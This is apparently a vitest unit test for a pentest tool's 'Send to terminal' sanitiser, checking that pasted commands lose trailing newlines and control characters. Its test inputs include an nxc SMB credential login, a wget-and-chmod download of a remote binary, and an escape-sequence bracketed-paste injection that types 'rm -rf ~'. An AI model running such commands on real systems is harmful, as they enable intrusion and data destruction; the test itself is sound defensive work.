import { describe, expect, it } from "vitest";
import { sendableText } from "../../../engines/terminal/sendText";

describe("sendableText (Send to terminal, RAV-89)", () => {
  it("keeps a filled command as it is, quoting included", () => {
    expect(sendableText("nxc smb 198.51.100.22 -u 'zzuser' -p 'P@ss w0rd!'")).toBe("nxc smb 198.51.100.22 -u 'zzuser' -p 'P@ss w0rd!'");
  });

  it("drops trailing line breaks, so no Enter is typed", () => {
    expect(sendableText("whoami\n")).toBe("whoami");
    expect(sendableText("whoami\r\n\r\n")).toBe("whoami");
  });

  it("keeps the line breaks inside a multi-line command, as line feeds, and its tabs", () => {
    expect(sendableText("cd /tmp\r\nwget http://192.0.2.10/zz\n\tchmod +x zz")).toBe("cd /tmp\nwget http://192.0.2.10/zz\n\tchmod +x zz");
  });

  it("drops ESC and every other control character, so a value can't end the bracketed paste and type keys", () => {
    expect(sendableText("echo zz\u001b[201~\rrm -rf ~\u0003\u0007\u007f\u009b")).toBe("echo zz[201~\nrm -rf ~");
  });
});
